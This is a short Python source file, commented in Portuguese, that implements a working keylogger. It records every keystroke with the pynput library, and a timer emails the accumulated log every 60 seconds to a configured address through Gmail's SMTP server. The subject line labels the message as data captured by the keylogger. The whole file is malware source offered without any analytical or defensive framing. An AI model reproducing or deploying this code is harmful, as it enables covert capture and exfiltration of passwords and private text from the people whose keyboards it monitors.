from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os

  #configurações do email#
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM", "")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO", "")
SENHA_EMAIL = os.getenv("SENHA_EMAIL", "")

log = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'dados capturados pelo keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email:", e)

        log = ""

    #agendar tempo para enviar o email a cada 60 segundos#
    timer = Timer(60, enviar_email)
    timer.daemon = True
    timer.start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            if key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.backspace:
                log = log[:-1]  # Remove o último caractere do log
            else:
                pass #ignorar ctrl, shift, etc.

#iniciar o envio de email e o keylogger#

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    try:
        listener.join()
    except KeyboardInterrupt:
        listener.stop()